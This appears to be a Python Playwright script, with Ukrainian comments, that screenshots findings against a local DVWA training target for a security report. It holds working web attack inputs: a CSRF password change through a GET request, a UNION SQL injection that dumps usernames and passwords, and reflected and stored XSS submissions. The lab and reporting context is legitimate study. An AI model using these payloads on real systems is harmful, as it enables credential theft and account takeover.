"""Знімки екрана локальної цілі DVWA для звіту (127.0.0.1 лише)."""
import re, os
from playwright.sync_api import sync_playwright
BASE="http://127.0.0.1:4280"; OUT=os.path.join(os.path.dirname(__file__),"screens")
os.makedirs(OUT,exist_ok=True)
def shot(pg,name): pg.screenshot(path=os.path.join(OUT,name+".png"),full_page=True); print("screen",name)
with sync_playwright() as p:
    b=p.chromium.launch(); ctx=b.new_context(viewport={"width":1100,"height":760}); pg=ctx.new_page()
    # setup db
    pg.goto(f"{BASE}/setup.php"); pg.click("input[name=create_db]"); pg.wait_for_load_state()
    # login
    pg.goto(f"{BASE}/login.php"); pg.fill("input[name=username]","admin"); pg.fill("input[name=password]","password")
    pg.click("input[name=Login]"); pg.wait_for_load_state()
    ctx.add_cookies([{"name":"security","value":"low","domain":"127.0.0.1","path":"/"}])
    shot(pg,"00_home")
    # F1 CSRF - виконуємо зміну пароля через GET і показуємо результат
    pg.goto(f"{BASE}/vulnerabilities/csrf/?password_new=hacked123&password_conf=hacked123&Change=Change")
    shot(pg,"F1_csrf")
    # повернути пароль
    pg.goto(f"{BASE}/vulnerabilities/csrf/?password_new=password&password_conf=password&Change=Change")
    # F2 weak session — натиснути Generate кілька разів, показати cookie в evidence вже є; показати сторінку
    pg.goto(f"{BASE}/vulnerabilities/weak_id/")
    for _ in range(3): pg.click("input[value=Generate]"); pg.wait_for_load_state()
    shot(pg,"F2_weak_session")
    # F4 SQLi
    pg.goto(f"{BASE}/vulnerabilities/sqli/?id=1%27+UNION+SELECT+user%2C+password+FROM+users+--+-&Submit=Submit")
    shot(pg,"F4_sqli")
    # F5 reflected XSS
    pg.goto(f"{BASE}/vulnerabilities/xss_r/?name=%3Cb%3EXSS-16%3C%2Fb%3E")
    shot(pg,"F5_xss_r")
    # F6 stored XSS
    pg.goto(f"{BASE}/vulnerabilities/xss_s/")
    pg.fill("input[name=txtName]","t16"); pg.fill("textarea[name=mtxMessage]","<b>stored16</b>")
    pg.click("input[name=btnSign]"); pg.wait_for_load_state(); shot(pg,"F6_xss_s")
    b.close()
print("done")
